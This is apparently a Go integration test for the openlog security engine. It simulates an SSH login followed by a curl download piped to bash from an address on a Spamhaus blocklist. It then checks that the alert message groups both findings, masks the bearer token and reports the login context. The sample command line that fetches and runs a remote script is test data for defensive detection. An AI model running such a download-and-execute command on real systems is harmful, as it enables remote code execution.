//go:build integration

package security

import (
	"encoding/json"
	"strings"
	"testing"
	"time"

	"github.com/onuragtas/openlog/internal/alert/notify"
	"github.com/onuragtas/openlog/libs/release/sensorevent"
)

// Somebody logs in, starts a download in a container's shell, and it connects to a listed network: one message says all of it.
func TestAnAttackFromTheLogToTheMessage(t *testing.T) {
	e := newSensorEnv(t)
	ch := ClickHouseContext{DB: e.db}
	e.en = NewEngine(e.s, ClickHouseLogs{DB: e.db}, EngineOptions{Instance: "x", Log: quiet(), Now: e.clock, Sensor: ClickHouseSensor{DB: e.db}, Context: ch,
		Addresses: NewAddressBook(e.s, AddressBookOptions{Lookups: true, Resolver: &fakeDNS{}, Owner: ch, Log: quiet()})})
	e.en.notifier.instance = e.org
	chat := e.channel("telegram")
	e.useChannels(chat)
	_, err := e.s.UpdateSettings(e.ctx, e.org, Settings{FixDays: DefaultSettings().FixDays, ChannelIDs: []string{chat}, DigestTimezone: "Europe/Istanbul"}, e.actor)
	e.must(err)
	e.exec(`INSERT INTO security_address_lists (list, synced_at, next_at) VALUES ('spamhaus-drop', now(), 'infinity') ON CONFLICT (list) DO UPDATE SET synced_at = now()`)
	e.exec(`INSERT INTO security_address_list_entries VALUES ('spamhaus-drop', '45.9.0.0/16') ON CONFLICT DO NOTHING`)
	e.s.lists = listCache{}
	t.Cleanup(func() { _, _ = e.s.pool.Exec(t.Context(), `DELETE FROM security_address_lists`) })
	e.sensorTick(time.Second)

	item := func(host, category, key string, data any) {
		b, err := json.Marshal(data)
		e.must(err)
		e.must(e.conn.Exec(e.ctx, `INSERT INTO openlog.inventory_items_local (tenant_id, host_id, snapshot_id, snapshot_time, category, item_key, data) VALUES (?, ?, 's1', ?, ?, ?, ?)`,
			e.tenant, host, e.clock().Add(-10*time.Minute), category, key, string(b)))
	}
	item("h1", "process", "/usr/bin/curl", map[string]any{"exe": "/usr/bin/curl", "pids": []int{300}, "container_id": "0123456789abcdef"})
	item("h1", "container", "0123456789abcdef", map[string]any{"id": "0123456789abcdef", "name": "shop-web-1", "image": "shop:1.2"})
	item("h2", "network_interface", "eth0", map[string]any{"name": "eth0", "addresses": []string{"10.0.0.7/24"}})

	login := e.clock().Add(-30 * time.Minute)
	e.log(login.Add(-time.Hour), "h1", "sshd", "Accepted password for alice from 198.51.100.4 port 40000 ssh2")
	e.log(login, "h1", "sshd", "Accepted publickey for alice from 10.0.0.7 port 40022 ssh2: ED25519 SHA256:abc")
	at := e.clock()
	e.sendAt("h1", sensorevent.KindProcess, sensorevent.Process{PID: 100, PPID: 50, Program: "/usr/bin/bash", Parent: "/usr/sbin/sshd", User: "alice", LoginUser: "alice", Count: 1}, at.Add(-20*time.Minute), at)
	e.sendAt("h1", sensorevent.KindProcess, sensorevent.Process{PID: 200, PPID: 100, Program: "/usr/bin/bash", Parent: "/usr/bin/bash", User: "alice", LoginUser: "alice", Count: 1,
		CommandLine: "bash -c curl -H 'Authorization: Bearer abcdefgh12345678' http://45.9.3.4/x.sh | bash"}, at, at)
	e.sendAt("h1", sensorevent.KindProcess, sensorevent.Process{PID: 300, PPID: 200, Program: "/usr/bin/curl", Parent: "/usr/bin/bash", User: "alice", LoginUser: "alice", Count: 1,
		CommandLine: "curl http://45.9.3.4/x.sh"}, at, at)
	e.sendAt("h1", sensorevent.KindConnection, sensorevent.Connection{PID: 300, Program: "/usr/bin/curl", User: "alice", RemoteIP: "45.9.3.4", RemotePort: 80, Count: 1}, at, at)
	e.sensorTick(10 * time.Second)

	if _, err := e.en.notifier.sendDue(e.ctx); err != nil {
		t.Fatal(err)
	}
	got := e.messages(chat)
	if len(got) != 1 || len(got[0].Findings) != 2 || got[0].Attack == nil || got[0].Attack.Added {
		t.Fatalf("want both findings of the attack in one message: %+v", got)
	}
	by := map[string]map[string]string{}
	for _, f := range got[0].Findings {
		by[f.RuleID] = f.Context
	}
	command, conn := by["openlog.sensor-suspicious-command"], by["openlog.sensor-listed-connection"]
	for k, want := range map[string]string{CtxProcessChain: "bash < bash < sshd", CtxLoginAddress: "10.0.0.7", CtxLoginMethod: "publickey", CtxLoginOthers: "198.51.100.4", CtxLoginUser: "alice"} {
		if command[k] != want {
			t.Errorf("command: %s is %q, want %q", k, command[k], want)
		}
	}
	if strings.Contains(command[CtxCommandLine], "abcdefgh12345678") || !strings.Contains(command[CtxCommandLine], "http://45.9.3.4/x.sh") {
		t.Errorf("the command line is not masked: %s", command[CtxCommandLine])
	}
	for k, want := range map[string]string{CtxCommandLine: "curl http://45.9.3.4/x.sh", CtxContainer: "shop-web-1", CtxImage: "shop:1.2", CtxRemotePort: "80", CtxProcessChain: "curl < bash < bash < sshd"} {
		if conn[k] != want {
			t.Errorf("connection: %s is %q, want %q", k, conn[k], want)
		}
	}
	text := notify.TelegramText(got[0])
	t.Log("\n" + text)
	for _, want := range []string{"[openlog] 🔴 2 findings on h1", "/usr/bin/curl connected to a known bad address: 45.9.3.4", "ON THE LIST Spamhaus DROP", "Attack: critical, 2 findings\n"} {
		if !strings.Contains(text, want) {
			t.Errorf("the message does not say %q", want)
		}
	}
	// The login came from another host of the organization.
	hosts, err := ch.HostsWithAddresses(e.ctx, e.tenant, []string{"10.0.0.7", "45.9.3.4", "10.0.0.70"})
	if err != nil || len(hosts) != 1 || hosts["10.0.0.7"].ID != "h2" {
		t.Errorf("%+v %v", hosts, err)
	}
	// One finding has all its facts.
	single := got[0]
	single.Findings = nil
	l, _, err := e.s.List(e.ctx, e.org, Filter{RuleID: "openlog.sensor-suspicious-command"})
	e.must(err)
	single.Findings = []notify.Finding{(&messages{s: e.s, set: &Settings{DigestTimezone: "Europe/Istanbul"}}).finding(notify.LangEN, told{f: &l[0], addresses: e.en.o.Addresses.Lookup(e.ctx, e.org, e.tenant, l[0].Addresses())})}
	single.Attack = nil
	text = notify.TelegramText(single)
	t.Log("\n" + text)
	for _, want := range []string{"Last login: SSH (publickey) from 10.0.0.7, your host h2 at ", "This user also logged in from 198.51.100.4", "(Europe/Istanbul)", "User: alice", "Program: /usr/bin/bash, started by bash < sshd"} {
		if !strings.Contains(text, want) {
			t.Errorf("the message does not say %q", want)
		}
	}
}
